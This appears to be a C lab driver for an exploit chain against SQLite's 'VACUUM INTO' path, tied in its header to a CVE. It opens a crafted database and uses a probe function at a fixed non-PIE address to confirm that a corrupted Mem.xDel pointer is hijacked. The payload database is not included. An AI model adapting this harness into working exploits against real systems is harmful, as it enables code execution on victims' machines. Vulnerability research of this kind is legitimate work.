/*
 * sim_acol.c - lab driver for the public CVE-2026-145459 chain, adapted by
 * acolname-lab (vague 29) from agents/pub145459-lab/sim_pub.c.
 *
 * Same input as BackupAgent2's compaction path: open the crafted database
 * READONLY, then run `VACUUM main INTO <out>` with the library defaults
 * (no PRAGMA: VACUUM itself sets SQLITE_WriteSchema, which lets the
 * schema rows type='index' / SQL 'CREATE TRIGGER' load and execute).
 *
 * Added for the aColName lab payload: a probe function acol_xdel_probe()
 * (target of the corrupted Mem.xDel in the lab build, -no-pie so its
 * address is fixed and known from `nm`) and the marker string acol_marker
 * (value of the corrupted Mem.z).
 *
 * usage: sim_acol run <malformed.db> <out.db>
 *        sim_acol query <db> <sql>
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include "sqlite3.h"

const char acol_marker[] = "/tmp/acolname-lab/ACOL_XDEL_MARKER\n";
char acol_fake_db[4096];   /* Mem.db factice : zone lisible a zero (db->pnBytesFreed==0) */
volatile int acol_hit = 0;
volatile unsigned long acol_arg = 0;

void acol_xdel_probe(void *p){
  acol_hit++;
  acol_arg = (unsigned long)(uintptr_t)p;
  fprintf(stderr, "ACOL_XDEL_CALLED hit=%d x0=%p\n", (int)acol_hit, p);
  if( p ){
    const unsigned char *b = (const unsigned char *)p;
    fprintf(stderr, "ACOL_XDEL_BYTES %02x %02x %02x %02x %02x %02x %02x %02x\n",
            b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]);
    if( memcmp(p, acol_marker, sizeof(acol_marker)) == 0 ){
      fprintf(stderr, "ACOL_XDEL_MARKER_MATCH %s", acol_marker);
    }
  }
  fflush(stderr);
}

int main(int argc, char **argv) {
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  if (argc >= 4 && strcmp(argv[1], "query") == 0) {
    rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
    if (rc != SQLITE_OK) {
      fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
              db ? sqlite3_errmsg(db) : "(no db)");
      return 2;
    }
    rc = sqlite3_exec(db, argv[3], 0, 0, &err);
    printf("query rc=%d extended=%d err=%s\n", rc,
           sqlite3_extended_errcode(db), err ? err : "(none)");
    sqlite3_free(err);
    sqlite3_close(db);
    return rc == SQLITE_OK ? 0 : 3;
  }
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out>   |   %s query <db> <sql>\n",
            argv[0], argv[0]);
    return 1;
  }
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  fprintf(stderr, "ACOL_END hit=%d arg=%p\n", (int)acol_hit, (void*)(uintptr_t)acol_arg);
  sqlite3_free(err);
  sqlite3_close(db);
  return rc == SQLITE_OK ? 0 : 3;
}
